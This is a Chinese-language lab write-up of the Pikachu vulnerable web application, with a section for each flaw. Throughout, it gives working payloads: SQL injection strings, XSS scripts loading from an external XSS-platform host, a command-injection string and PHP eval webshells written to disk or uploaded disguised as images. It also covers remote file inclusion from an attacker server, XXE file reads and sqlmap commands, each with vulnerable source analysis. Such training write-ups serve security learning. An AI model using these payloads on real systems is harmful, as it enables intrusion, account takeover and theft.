---
title: pikachu-入门
date: 2026-11-28 11:45:00
categories:
  - [技术, 安全]
tags: [安全, 渗透测试, 靶场]
---

## 一、暴力破解

### 1. 基于表单的暴力破解

直接通过 yakit 抓包，发送到 Fuzzer模块，配置字典爆破

![QQ_2026-11-17_17-38-30.png](/img/posts/pikachu/01.webp)

发现一个响应与其他不同的

![QQ_2026-11-17_17-38-07.png](/img/posts/pikachu/02.webp)

爆破成功

```
......

</form>
<p> login success</p>
</div><!-- /.widget-main -->

......
```

源码分析

```php
......

if(isset($_POST['submit']) && $_POST['username'] && $_POST['password']){

    $username = $_POST['username'];
    $password = $_POST['password'];
    $sql = "select * from users where username=? and password=md5(?)";
    $line_pre = $link->prepare($sql);

    $line_pre->bind_param('ss',$username,$password);

    if($line_pre->execute()){
        $line_pre->store_result();
        if($line_pre->num_rows>0){
            $html.= '<p> login success</p>';

        } else{
            $html.= '<p> username or password is not exists～</p>';
        }

    } else{
        $html.= '<p>执行错误:'.$line_pre->errno.'错误信息:'.$line_pre->error.'</p>';
    }

}
......
```

没有任何限制，单纯检验是否正确

### 2. 验证码绕过（on server）

相较于第一步，每次提交表单时需要附加一个验证码

![QQ_2026-11-17_20-01-20.png](/img/posts/pikachu/03.webp)

但经过实测发现，这里可能存在一个逻辑问题

```
正常情况：
服务器下发——>验证码A——>提交表单+验证码A

账号或密码错误

服务器下发——>验证码B——>返回表单提交页——>提交表单+验证码B

......
```

```
实际情况：
服务器下发——>验证码A——>提交表单+验证码A

账号或密码错误

返回表单提交页——>服务器下发——>验证码B——>提交表单+验证码B

......
```

也就是说，再一次爆破中，只要我们不回到新的表单提交页面，就不会得到新的验证码，导致旧的验证码可以反复使用

yakit 抓2个包，一个得到验证码，一个用于爆破

![QQ_2026-11-17_20-11-06.png](/img/posts/pikachu/04.webp)

![QQ_2026-11-17_20-13-04.png](/img/posts/pikachu/05.webp)

源码分析

```php
......

if(isset($_POST['submit'])) {
    if (empty($_POST['username'])) {
        $html .= "<p class='notice'>用户名不能为空</p>";
    } else {
        if (empty($_POST['password'])) {
            $html .= "<p class='notice'>密码不能为空</p>";
        } else {
            if (empty($_POST['vcode'])) {
                $html .= "<p class='notice'>验证码不能为空哦！</p>";
            } else {
//              验证验证码是否正确
                if (strtolower($_POST['vcode']) != strtolower($_SESSION['vcode'])) {
                    $html .= "<p class='notice'>验证码输入错误哦！</p>";
                    //应该在验证完成后,销毁该$_SESSION['vcode']
                }else{

                    $username = $_POST['username'];
                    $password = $_POST['password'];
                    $vcode = $_POST['vcode'];

                    $sql = "select * from users where username=? and password=md5(?)";
                    $line_pre = $link->prepare($sql);

                    $line_pre->bind_param('ss',$username,$password);

                    if($line_pre->execute()){
                        $line_pre->store_result();
                        //虽然前面做了为空判断,但最后,却没有验证验证码!!!
                        if($line_pre->num_rows()==1){
                            $html.='<p> login success</p>';
                        }else{
                            $html.= '<p> username or password is not exists～</p>';
                        }
                    }else{
                        $html.= '<p>执行错误:'.$line_pre->errno.'错误信息:'.$line_pre->error.'</p>';
                    }
                }
            }
        }
    }
}
......

```

看了源码后，前面的猜测有误，漏洞的真正成因是，第一次验证码认证成功后，进入到表单认证，但没有进入新的表单提交页面，也就不会跳出判断得到新的验证码，整个爆破循环是在第一个验证码的基础上执行

### 3. 验证码绕过（on client）

从题目可知，验证码是在本机上获取的，审查前端可知 Javascript 发送验证码

![QQ_2026-11-17_20-25-18.png](/img/posts/pikachu/06.webp)

浏览器设置禁用 Javascript 即可

![QQ_2026-11-17_20-26-16.png](/img/posts/pikachu/07.webp)

接着就是爆破

![QQ_2026-11-17_20-27-56.png](/img/posts/pikachu/08.webp)

源码分析

```php
......

<script language="javascript" type="text/javascript">
    var code; //在全局 定义验证码
    function createCode() {
        code = "";
        var codeLength = 5;//验证码的长度
        var checkCode = document.getElementById("checkCode");
        var selectChar = new Array(0, 1, 2, 3, 4, 5, 6, 7, 8, 9,'A','B','C','D','E','F','G','H','I','J','K','L','M','N','O','P','Q','R','S','T','U','V','W','X','Y','Z');//所有候选组成验证码的字符，当然也可以用中文的

        for (var i = 0; i < codeLength; i++) {
            var charIndex = Math.floor(Math.random() * 36);
            code += selectChar[charIndex];
        }
        //alert(code);
        if (checkCode) {
            checkCode.className = "code";
            checkCode.value = code;
        }
    }

    function validate() {
        var inputCode = document.querySelector('#bf_client .vcode').value;
        if (inputCode.length <= 0) {
            alert("请输入验证码！");
            return false;
        } else if (inputCode != code) {
            alert("验证码输入错误！");
            createCode();//刷新验证码
            return false;
        }
        else {
            return true;
        }
    }

    createCode();
</script>
......
```

看了一下，就是单纯在前端生成验证码，禁用掉即可

### 4. token防爆破

yakit 中构造攻击序列

第一个包

一个正则匹配提取响应中的 token 值，一个 fuzz 变量选取字典用于爆破

![QQ_2026-11-25_18-57-58.png](/img/posts/pikachu/09.webp)

第二个包

构造 payload（从第一个包中拿取）

![QQ_2026-11-25_18-59-09.png](/img/posts/pikachu/10.webp)

为了防止服务器异常，在第一包中限制速率

![QQ_2026-11-25_19-01-02.png](/img/posts/pikachu/11.webp)

开始执行

发现与众不同的一个响应长度

![QQ_2026-11-25_19-01-58.png](/img/posts/pikachu/12.webp)

爆破成功

![QQ_2026-11-25_19-02-35.png](/img/posts/pikachu/13.webp)

源码分析

```php
......

if(isset($_POST['submit']) && $_POST['username'] && $_POST['password'] && $_POST['token']){

    $username = $_POST['username'];
    $password = $_POST['password'];
    $token = $_POST['token'];

    $sql = "select * from users where username=? and password=md5(?)";
    $line_pre = $link->prepare($sql);

    $line_pre->bind_param('ss',$username,$password);

    if($token == $_SESSION['token']){

        if($line_pre->execute()){
            $line_pre->store_result();
            if($line_pre->num_rows>0){
                $html.= '<p> login success</p>';

            } else{
                $html.= '<p> username or password is not exists～</p>';
            }

        }else{
            $html.= '<p>执行错误:'.$line_pre->errno.'错误信息:'.$line_pre->error.'</p>';
        }

    }else{
        $html.= '<p> csrf token error</p>';
    }

}

//生成token
set_token();
......

```

每次发包时，都会返回一个 token 值，下次发包时需要带上这个 token 值才能通过验证

## 二、Cross-Site Scripting

### 1. 反射型XSS（get）

先输入 `<script>alert(1)</script>`，发现有字数上限

![QQ_2026-11-25_20-30-44.png](/img/posts/pikachu/14.webp)

但在 url 栏的 ?message= 即可绕过字数限制

所以，构造 payload ：

```bash
?message=%3Cscript%3Ealert%28%27awawawawawa%27%29%3C%2Fscript%3E
```

![QQ_2026-11-25_20-35-24.png](/img/posts/pikachu/15.webp)

源码分析

```php
......

if(isset($_GET['submit'])){
    if(empty($_GET['message'])){
        $html.="<p class='notice'>输入'kobe'试试-_-</p>";
    }else{
        if($_GET['message']=='kobe'){
            $html.="<p class='notice'>愿你和{$_GET['message']}一样，永远年轻，永远热血沸腾！</p><img src='{$PIKA_ROOT_DIR}assets/images/nbaplayer/kobe.png' />";
        }else{
            $html.="<p class='notice'>who is {$_GET['message']},i don't care!</p>";
        }
    }
}
......
```

上传的参数直接拼接到对应位置，无任何过滤

### 2. 反射型（post）

先登录 admin / 123456

抓包，输入 payload ：

```php
message=<script>alert(document.cookie)</script>
```

得到：

![QQ_2026-11-25_20-47-56.png](/img/posts/pikachu/16.webp)

源码分析

```php
......

if(isset($_POST['submit'])){
    if(empty($_POST['message'])){
        $html.="<p class='notice'>输入'kobe'试试-_-</p>";
    }else{

        //下面直接将前端输入的参数原封不动的输出了,出现xss
        if($_POST['message']=='kobe'){
            $html.="<p class='notice'>愿你和{$_POST['message']}一样，永远年轻，永远热血沸腾！</p><img src='{$PIKA_ROOT_DIR}assets/images/nbaplayer/kobe.png' />";
        }else{
            $html.="<p class='notice'>who is {$_POST['message']},i don't care!</p>";
        }
    }
}
......
```

和 题1 原理一样，直接拼接到页面

### 3. 储存型XSS

构造 payload：

```php
<script src="http://172.30.161.249/bluelotus/"></script>
```

这里借助 蓝莲花xss平台

![QQ_2026-11-25_21-03-20.png](/img/posts/pikachu/17.webp)

原理：和 1、2 题一样，同样没做过滤，只不过现在是储存在评论区，危害更严重

### 4. DOM型XSS

输入的 payload 变成了超链接

![QQ_2026-11-25_21-09-06.png](/img/posts/pikachu/18.webp)

构造 payload ：

```bash
http://172.30.161.249/bluelotus/
```

攻击可得：

![QQ_2026-11-25_21-11-18.png](/img/posts/pikachu/19.webp)

### 5. DOM型XSS-X

构造 payload ：

```bash
http://172.30.161.249/bluelotus/
```

![QQ_2026-11-25_21-15-18.png](/img/posts/pikachu/20.webp)

原理和 题5 一样，只不过访问要点 2次

### 6. XSS 盲打 （待补充）

## 三、CSRF

### 1. CSRF（get）

被攻击者：kobe / 123456

攻击者：kevin / 123456

先看看 kobe 的个人信息

![QQ_2026-11-24_11-42-02.png](/img/posts/pikachu/21.webp)

思路：

只要在 kobe 登录的情况下，访问攻击者发送更改信息的网站，即可修改信息

现在来到 kevin 视角

```bash
# 将这段链接发送给 kobe
http://127.0.0.1/pikachu/vul/csrf/csrfget/csrf_get_edit.php?sex=hack&phonenum=hack&add=hack&email=hack&submit=submit
```

```bash
# 生成短链接
https://vvrl.cc/cn/bj9d49
```

kobe 访问：https://vvrl.cc/cn/bj9d49

信息被修改

![QQ_2026-11-24_11-51-01.png](/img/posts/pikachu/22.webp)

### 2. CSRF（post）

## 四、SQL-Inject

### 1. 数字型注入（POST）

构造 payload ：

```bash
id=-1+or+1=1+--+&submit=%E6%9F%A5%E8%AF%A2
```

输出所有内容

![QQ_2026-11-23_10-34-59.png](/img/posts/pikachu/23.webp)

源码分析

```php
......

if(isset($_POST['submit']) && $_POST['id']!=null){
    //这里没有做任何处理，直接拼到select里面去了,形成Sql注入
    $id=$_POST['id'];
    $query="select username,email from member where id=$id";
    $result=execute($link, $query);
    //这里如果用==1,会严格一点
    if(mysqli_num_rows($result)>=1){
        while($data=mysqli_fetch_assoc($result)){
            $username=$data['username'];
            $email=$data['email'];
            $html.="<p class='notice'>hello,{$username} <br />your email is: {$email}</p>";
        }
    }else{
        $html.="<p class='notice'>您输入的user id不存在，请重新输入！</p>";
    }
}
......

```

传入 id 为 -1+or+1=1+--+，在后端构成：

```sql
select username,email from member where id= -1 or 1=1 #注释
```

因为 1=1 为 true，id 的最终值为 true ，故返回所有数据

### 2. 字符型注入（GET）

构造 payload ：

```bash
?name=awa'+or+1=1+--+
```

输出所有内容

![QQ_2026-11-23_10-45-12.png](/img/posts/pikachu/24.webp)

源码分析

```php
......

if(isset($_GET['submit']) && $_GET['name']!=null){
    //这里没有做任何处理，直接拼到select里面去了
    $name=$_GET['name'];
    //这里的变量是字符型，需要考虑闭合
    $query="select id,email from member where username='$name'";
    $result=execute($link, $query);
    if(mysqli_num_rows($result)>=1){
        while($data=mysqli_fetch_assoc($result)){
            $id=$data['id'];
            $email=$data['email'];
            $html.="<p class='notice'>your uid:{$id} <br />your email is: {$email}</p>";
        }
    }else{

        $html.="<p class='notice'>您输入的username不存在，请重新输入！</p>";
    }
}
......

```

传入 name 为 awa'+or+1=1+--+，在后端构成：

```sql
select id,email from member where username='awa' or 1=1#'
```

将原先的单引号 ‘ 注释掉了，同时构造的 payload 符合规则，传入参数true，返回所有数据

### 3. 搜索型注入

构造 payload ：

```bash
?name=ko%'+or+1=1+--+
```

输出所有内容

![QQ_2026-11-23_10-56-53.png](/img/posts/pikachu/25.webp)

源码分析

```php
......

if(isset($_GET['submit']) && $_GET['name']!=null){

    //这里没有做任何处理，直接拼到select里面去了
    $name=$_GET['name'];

    //这里的变量是模糊匹配，需要考虑闭合
    $query="select username,id,email from member where username like '%$name%'";
    $result=execute($link, $query);
    if(mysqli_num_rows($result)>=1){
        //彩蛋:这里还有个xss
        $html2.="<p class='notice'>用户名中含有{$_GET['name']}的结果如下：<br />";
        while($data=mysqli_fetch_assoc($result)){
            $uname=$data['username'];
            $id=$data['id'];
            $email=$data['email'];
            $html1.="<p class='notice'>username：{$uname}<br />uid:{$id} <br />email is: {$email}</p>";
        }
    }else{

        $html1.="<p class='notice'>0o。..没有搜索到你输入的信息！</p>";
    }
......
    
```

传入 name 为 ko%'+or+1=1+--+，在后端构成：

```sql
select username,id,email from member where username like '%ko%'+or+1=1 #%'
```

like 是 sql 语法里的搜索功能，构造 payload 后还传入了一个 1=1（true），故返回所有数据

### 4. xx型注入

构造 payload ：

```bash
?name=-1')+or+1=1+--+
```

输出全部内容

![QQ_2026-11-23_11-09-37.png](/img/posts/pikachu/26.webp)

源码分析

```php
......

if(isset($_GET['submit']) && $_GET['name']!=null){
    //这里没有做任何处理，直接拼到select里面去了
    $name=$_GET['name'];
    //这里的变量是字符型，需要考虑闭合
    $query="select id,email from member where username=('$name')";
    $result=execute($link, $query);
    if(mysqli_num_rows($result)>=1){
        while($data=mysqli_fetch_assoc($result)){
            $id=$data['id'];
            $email=$data['email'];
            $html.="<p class='notice'>your uid:{$id} <br />your email is: {$email}</p>";
        }
    }else{

        $html.="<p class='notice'>您输入的username不存在，请重新输入！</p>";
    }
}

......
```

传入 name 为 -1')+or+1=1+--+，在后端构成：

```sql
select id,email from member where username=('-1')+or+1=1 #')
```

最终传入的参数为 true ，故返回所有内容

### 5. insert/update注入

构造 payload ：

```sql
1' or extractvalue(1, concat(0x7e,(select database()),0x7e)) or '
```

```sql
1' or e
```

（本质报错注入）

### 6. 盲注

先构造 payload ，发现存在注入

```bash
kobe
```

```bash
your uid:3
your email is: hack
```

```sql
kobe'+and+1=1+--+
```

```bash
your uid:3
your email is: hack
```

```sql
kobe'+and+1=2+--+
```

```bash
您输入的username不存在，请重新输入！
```

yakit 抓包，进行手工盲注流程：

```sql
?name=kobe%27+order+by+{{int(1-20)}}+--+
```

![QQ_2026-11-28_11-12-43.png](/img/posts/pikachu/27.webp)

```sql
?name=kobe%27+and+length(database())={{int(1-20)}}+--+
```

![QQ_2026-11-28_11-18-06.png](/img/posts/pikachu/28.webp)

得知当前数据库名称长度为 7

取名

```sql
?name=kobe%27+and+ord(substr(database(),1,1))={{int(1-200)}}+--+

# ord()将内容转换成数字，substr(字符串,a,b)从字符串的a位置开始，取b位出来
```

![QQ_2026-11-28_11-26-06.png](/img/posts/pikachu/29.webp)

112 对应的 ascii码 为：p

同理，持续上述步骤，得出 database ( ) 名称为：

```sql
112 105 107 97 99 104 117

pikachu
```

自动化工具，sqlmap

```sql
python sqlmap.py -u http://127.0.0.1/pikachu/vul/sqli/sqli_blind_b.php?name='&'submit=%E6%9F%A5%E8%AF%A2# --batch --dbs	
```

![QQ_2026-11-28_11-41-11.png](/img/posts/pikachu/30.webp)

源码分析

```sql
......

$html='';
if(isset($_GET['submit']) && $_GET['name']!=null){
    $name=$_GET['name'];//这里没有做任何处理，直接拼到select里面去了
    $query="select id,email from member where username='$name'";//这里的变量是字符型，需要考虑闭合
    //mysqi_query不打印错误描述,即使存在注入,也不好判断
    $result=mysqli_query($link, $query);//
//     $result=execute($link, $query);
    if($result && mysqli_num_rows($result)==1){
        while($data=mysqli_fetch_assoc($result)){
            $id=$data['id'];
            $email=$data['email'];
            $html.="<p class='notice'>your uid:{$id} <br />your email is: {$email}</p>";
        }
    }else{

        $html.="<p class='notice'>您输入的username不存在，请重新输入！</p>";
    }
}
......

```

和正常的 sql 拼接一样，只不过是没有提示，需要慢慢判读

## 五、RCE

### 1. exec ‘ping’

payload：

```bash
127.0.0.1 | dir
```

![QQ_2026-11-24_14-16-22.png](/img/posts/pikachu/31.webp)

源码分析

```php
......

if(isset($_POST['submit']) && $_POST['ipaddress']!=null){
    $ip=$_POST['ipaddress'];
//     $check=explode('.', $ip);可以先拆分，然后校验数字以范围，第一位和第四位1-255，中间两位0-255
    if(stristr(php_uname('s'), 'windows')){
//         var_dump(php_uname('s'));
        $result.=iconv('GBK','UTF-8//IGNORE',shell_exec('ping '.$ip));//直接将变量拼接进来，没做处理
    }else {
        $result.=iconv('GBK','UTF-8//IGNORE',shell_exec('ping -c 4 '.$ip));
    }

}
......

```

payload 传到后端变成得到

```php
shell_exec(ping 127.0.0.1 | dir)
```

执行了 ping 和 dir 2个指令

### 2. exec ‘evel’

payload：

```php
fputs(fopen('shell.php','w'),'<?php @eval($_POST["cmd"]);?>');
```

同目录下生成了 shell.php 文件

蚁剑连接即可

![QQ_2026-11-24_14-54-20.png](/img/posts/pikachu/32.webp)

![QQ_2026-11-24_14-55-28.png](/img/posts/pikachu/33.webp)

源码分析

```php
......

if(isset($_POST['submit']) && $_POST['txt'] != null){
    if(@!eval($_POST['txt'])){
        $html.="<p>你喜欢的字符还挺奇怪的!</p>";

    }

}
......
```

后端直接执行 payload：

```php
eval(fputs(fopen('shell.php','w'),'<?php @eval($_POST["cmd"]);?>'););
```

## 六、File Inclusion

（说明：这里借助第八类的文件上传漏洞）

### 1. file inclusion（local）

yakit 抓包，构造 payload ：

```bash
?filename=../..%2Funsafeupload%2Fuploads%2Fphpinfo.php&submit=%E6%8F%90%E4%BA%A4
```

![QQ_2026-11-28_10-35-03.png](/img/posts/pikachu/34.webp)

源码分析：

```php
......

if(isset($_GET['submit']) && $_GET['filename']!=null){
    $filename=$_GET['filename'];
    include "include/$filename";//变量传进来直接包含,没做任何的安全限制
//     //安全的写法,使用白名单，严格指定包含的文件名
//     if($filename=='file1.php' || $filename=='file2.php' || $filename=='file3.php' || $filename=='file4.php' || $filename=='file5.php'){
//         include "include/$filename";

//     }
}
......
```

直接访问文件相对位置，无任何防范

### 2. file include（remote）

先通过 python 开启临时服务器（有一个执行 phpinfo ( ) 的文件）

```php
python -m http.server 7999
```

![QQ_2026-11-28_10-39-40.png](/img/posts/pikachu/35.webp)

构造 payload ：

```php
?filename=http://<攻击者ip>:7999/phpinfo.php
```

![QQ_2026-11-28_10-41-08.png](/img/posts/pikachu/36.webp)

源码分析

```php
......

$html='';
if(isset($_GET['submit']) && $_GET['filename']!=null){
    $filename=$_GET['filename'];
    include "$filename";//变量传进来直接包含,没做任何的安全限制

}
......
```

访问了攻击者服务器的恶意文件，导致被攻击

## 七、Filedownload

### 1. filedownload

抓包，构造payload

```bash
?filename=../execdownload.php
```

![QQ_2026-11-24_16-08-07.png](/img/posts/pikachu/37.webp)

 下载成功

![QQ_2026-11-24_16-09-10.png](/img/posts/pikachu/38.webp)

源码分析

本质没限制范围，导致可以读取目录的任意位置

## 八、Fileupload

（说明：这里借助第六类的文件包含漏洞）

### 1. client check

选择文件，上传时抓包

![QQ_2026-11-24_15-17-48.png](/img/posts/pikachu/39.webp)

```php
GIF89a   # 伪装gif动图
<?php @eval($_POST['cmd']);?>
```

修改 test.png 为 test.php，上传成功

![QQ_2026-11-24_15-19-04.png](/img/posts/pikachu/40.webp)

用蚁剑连接：

```php
http://127.0.0.1/pikachu/vul/fileinclude/fi_local.php?filename=../../unsafeupload/uploads/test.php&submit=%E6%8F%90%E4%BA%A4
```

![QQ_2026-11-24_15-37-32.png](/img/posts/pikachu/41.webp)

源码分析

```php
......

<script>
    function checkFileExt(filename)
    {
        var flag = false; //状态
        var arr = ["jpg","png","gif"];
        //取出上传文件的扩展名
        var index = filename.lastIndexOf(".");
        var ext = filename.substr(index+1);
        //比较
        for(var i=0;i<arr.length;i++)
        {
            if(ext == arr[i])
            {
                flag = true; //一旦找到合适的，立即退出循环
                break;
            }
        }
        //条件判断
        if(!flag)
        {
            alert("上传的文件不符合要求，请重新选择！");
            location.reload(true);
        }
    }
</script>
......

```

对上传的文件只在前端进行检测，我们先上传正常带有 png后缀 的木马文件，在最后完成上传前通过抓包将 .png 改为了 .php ,最终上传了 .php 文件

从而实现了前端绕过

### 2. MIME type

跟第 1 题差不多，只不过 Content-Type 限制为 image/png

![QQ_2026-11-24_15-46-11.png](/img/posts/pikachu/42.webp)

![QQ_2026-11-24_15-47-08.png](/img/posts/pikachu/43.webp)

源码分析

```php
......

$html='';
if(isset($_POST['submit'])){
    $type=array('jpg','jpeg','png');//指定类型
    $mime=array('image/jpg','image/jpeg','image/png');
    $save_path='uploads'.date('/Y/m/d/');//根据当天日期生成一个文件夹
    $upload=upload('uploadfile','512000',$type,$mime,$save_path);//调用函数
    if($upload['return']){
        $html.="<p class='notice'>文件上传成功</p><p class='notice'>文件保存的路径为：{$upload['save_path']}</p>";
    }else{
        $html.="<p class=notice>{$upload['error']}</p>";

    }
}
......

```

这里检测的是 文件后缀 和 MIME类型

### 3. getimagesize

getimagesize ( ) 函数会严格检测文件的大小是否符合，所以我们应该在真正的图片中插入木马

用随波逐流工具

![QQ_2026-11-24_16-03-09.png](/img/posts/pikachu/44.webp)

上传，借助文件包含漏洞即可

![QQ_2026-11-24_16-02-37.png](/img/posts/pikachu/45.webp)

## 九、Over Permission

### 1. 水平越权

先登录 lucy / 123456 账号

![QQ_2026-11-24_16-21-07.png](/img/posts/pikachu/46.webp)

在该页面抓包，修改 payload

```bash
?username=kobe&submit=%E7%82%B9%E5%87%BB%E6%9F%A5%E7%9C%8B%E4%B8%AA%E4%BA%BA%E4%BF%A1%E6%81%AF
```

成功进入到 kobe 的信息页面

![QQ_2026-11-24_16-22-36.png](/img/posts/pikachu/47.webp)

源码分析

```php
......

if(isset($_GET['submit']) && $_GET['username']!=null){
    //没有使用session来校验,而是使用的传进来的值，权限校验出现问题,这里应该跟登录态关系进行绑定
    $username=escape($link, $_GET['username']);
    $query="select * from member where username='$username'";
    $result=execute($link, $query);
    if(mysqli_num_rows($result)==1){
        $data=mysqli_fetch_assoc($result);
        $uname=$data['username'];
        $sex=$data['sex'];
        $phonenum=$data['phonenum'];
        $add=$data['address'];
        $email=$data['email'];
......

```

没有做账号的一对一 session 检验，导致 账号A 可以跳转到 账号B

### 2. 垂直越权

先登录 admin / 123456，获得添加用户的页面 url

```bash
http://127.0.0.1/pikachu/vul/overpermission/op2/op2_admin_edit.php
```

![QQ_2026-11-24_20-32-06.png](/img/posts/pikachu/48.webp)

退出登录，再登录 pikachu / 000000，同时访问添加用户的页面 url

发现 pikachu 也可以进行相关操作

![QQ_2026-11-24_20-33-11.png](/img/posts/pikachu/49.webp)

源码分析

```php
......

$link=connect();
if(!check_op2_login($link)){
    header("location:op2_login.php");
    exit();
}
if(isset($_POST['submit'])){
    if($_POST['username']!=null && $_POST['password']!=null){//用户名密码必填
        $getdata=escape($link, $_POST);//转义
        $query="insert into member(username,pw,sex,phonenum,email,address) values('{$getdata['username']}',md5('{$getdata['password']}'),'{$getdata['sex']}','{$getdata['phonenum']}','{$getdata['email']}','{$getdata['address']}')";
        $result=execute($link, $query);
        if(mysqli_affected_rows($link)==1){//判断是否插入
            header("location:op2_admin.php");
        }else {
            $html.="<p>修改失败,请检查下数据库是不是还是活着的</p>";

        }
    }
}
......

```

只判断是否登录，没有做其他检验，只要普通用户能拿到修改信息的操作页面，也可以执行相关权限

## 十、目录遍历

### 1. 目录遍历

任意文件路径均可访问，例如 payload：

```bash
http://127.0.0.1/pikachu/vul/dir/dir_list.php?title=../../rce/rce.php
```

源码分析

```php
......

$html='';
if(isset($_GET['title'])){
    $filename=$_GET['title'];
    //这里直接把传进来的内容进行了require(),造成问题
    require "soup/$filename";
//    echo $html;
}
?>
......
```

没有进行任何限制，路径下文件存在就读取

## 十一、敏感信息泄露

### 1. IcanseeyouABC

没啥好说的，浏览器 F12 打开开发者模式找到隐藏信息

![QQ_2026-11-24_21-13-44.png](/img/posts/pikachu/50.webp)

## 十二、PHP反序列化

### 1. PHP反序列化漏洞

构造 payload：

```php
O:1:"S":1:{s:4:"test";s:69:"<script>window.location.replace('https://www.bilibili.com/')</script>";}
```

成功跳转到 b站

![QQ_2026-11-24_21-26-17.png](/img/posts/pikachu/51.webp)

源码分析

```php
......

class S{
    var $test = "pikachu";
    function __construct(){
        echo $this->test;
    }
}

//O:1:"S":1:{s:4:"test";s:29:"<script>alert('xss')</script>";}
$html='';
if(isset($_POST['o'])){
    $s = $_POST['o'];
    if(!@$unser = unserialize($s)){
        $html.="<p>大兄弟,来点劲爆点儿的!</p>";
    }else{
        $html.="<p>{$unser->test}</p>";
    }

}
......
```

构造 序列化后的内容，unserialize ( ) 函数接收后再次序列化还原并执行

## 十三、XXE

### 1. XXE漏洞

通过定义一个名为"f"的外部实体，它的内容来自于Windows系统中的hosts文件。然后在XML中引用了这个外部实体，这样在解析XML时，就会尝试解析并读取文件的内容。

构造 payload ：

```xml
<?xml version="1.0"?>

<!DOCTYPE ANY[

<!ENTITY a SYSTEM "file:///C:/Windows/win.ini">

]>

<x>&a;</x>
```

![QQ_2026-11-28_10-51-56.png](/img/posts/pikachu/52.webp)

## 十四、URL重定向

### 1. 不安全的url跳转

在最后一句中，可以添加一个参数 url

![QQ_2026-11-19_17-53-10.png](/img/posts/pikachu/53.webp)

测试：?url= https://www.bilibili.com/  

![QQ_2026-11-19_17-56-26.png](/img/posts/pikachu/54.webp)

成功跳转

![QQ_2026-11-19_17-57-01.png](/img/posts/pikachu/55.webp)

源码分析：

![QQ_2026-11-19_17-57-30.png](/img/posts/pikachu/56.webp)

url先检测参数，如果 url 都不匹配，就会执行 location:{$url}，即任意地址

## 十五、SSRF

### 1. SSRF（curl）

为了测试，现在本机上开个临时服务器

```python
python -m http.server 7999
```

![QQ_2026-11-25_13-28-48.png](/img/posts/pikachu/57.webp)

构造 payload ：

```bash
http://127.0.0.1/pikachu/vul/ssrf/ssrf_curl.php?url=http://172.30.161.245:7999/
```

跳转成功

![QQ_2026-11-25_13-29-58.png](/img/posts/pikachu/58.webp)

源码分析

```php
......

if(isset($_GET['url']) && $_GET['url'] != null){

    //接收前端URL没问题,但是要做好过滤,如果不做过滤,就会导致SSRF
    $URL = $_GET['url'];
    $CH = curl_init($URL);
    curl_setopt($CH, CURLOPT_HEADER, FALSE);
    curl_setopt($CH, CURLOPT_SSL_VERIFYPEER, FALSE);
    $RES = curl_exec($CH);
    curl_close($CH) ;
//ssrf的问是:前端传进来的url被后台使用curl_exec()进行了请求,然后将请求的结果又返回给了前端。
//除了http/https外,curl还支持一些其他的协议curl --version 可以查看其支持的协议,telnet
//curl支持很多协议，有FTP, FTPS, HTTP, HTTPS, GOPHER, TELNET, DICT, FILE以及LDAP
    echo $RES;

}
......
```

未对 url 进行过滤，导致任意 url 都可以访问，同时返回信息

### 2. SSRF（file_get_content）

构造 payload ：

```php
?file=php://filter/read=convert.base64-encode/resource=./ssrf_fgc.php
```

返回 访问文件的 base64 加密源码

![QQ_2026-11-25_13-49-42.png](/img/posts/pikachu/59.webp)

```php
PD9waHAKLyoqCiAqIENyZWF0ZWQgYnkgcnVubmVyLmhhbgogKiBUaGVyZSBpcyBub3RoaW5nIG5ldyB1bmRlciB0aGUgc3VuCiAqLwoKCiRTRUxGX1BBR0UgPSBzdWJzdHIoJF9TRVJWRVJbJ1BIUF9TRUxGJ10sc3RycnBvcygkX1NFUlZFUlsnUEhQX1NFTEYnXSwnLycpKzEpOwoKaWYgKCRTRUxGX1BBR0UgPSAic3NyZl9mZ2MucGhwIil7CiAgICAkQUNUSVZFID0gYXJyYXkoJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJycsJ2FjdGl2ZSBvcGVuJywnJywnJywnYWN0aXZlJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJywnJyk7Cn0KCiRGSUxFRElSID0gJF9TRVJWRVJbJ1BIUF9TRUxGJ107CiRSRCA9IGV4cGxvZGUoJy8nLCRGSUxFRElSKVsxXSAuICcvJzsKJFJEID0gJFJEID09ICd2dWwvJyA/ICcnIDogJFJEOwoKCiRQSUtBX1JPT1RfRElSID0gICIuLi8uLi8iOwppbmNsdWRlX29uY2UgJFBJS0FfUk9PVF9ESVIuJ2hlYWRlci5waHAnOwoKCi8v6K+75Y+WUEhQ5paH5Lu255qE5rqQ56CBOnBocDovL2ZpbHRlci9yZWFkPWNvbnZlcnQuYmFzZTY0LWVuY29kZS9yZXNvdXJjZT1zc3JmLnBocAovL+WGhee9keivt+axgjpodHRwOi8veC54LngueC94eC5pbmRleAppZihpc3NldCgkX0dFVFsnZmlsZSddKSAmJiAkX0dFVFsnZmlsZSddICE9bnVsbCl7CiAgICAkZmlsZW5hbWUgPSAkX0dFVFsnZmlsZSddOwogICAgJHN0ciA9IGZpbGVfZ2V0X2NvbnRlbnRzKCRmaWxlbmFtZSk7CiAgICBlY2hvICRzdHI7Cn0KCgoKPz4KCgo8ZGl2IGNsYXNzPSJtYWluLWNvbnRlbnQiPgogICAgPGRpdiBjbGFzcz0ibWFpbi1jb250ZW50LWlubmVyIj4KICAgICAgICA8ZGl2IGNsYXNzPSJicmVhZGNydW1icyBhY2Utc2F2ZS1zdGF0ZSIgaWQ9ImJyZWFkY3J1bWJzIj4KICAgICAgICAgICAgPHVsIGNsYXNzPSJicmVhZGNydW1iIj4KICAgICAgICAgICAgICAgIDxsaT4KICAgICAgICAgICAgICAgICAgICA8aSBjbGFzcz0iYWNlLWljb24gZmEgZmEtaG9tZSBob21lLWljb24iPjwvaT4KICAgICAgICAgICAgICAgICAgICA8YSBocmVmPSJzc3JmLnBocCI+PC9hPgogICAgICAgICAg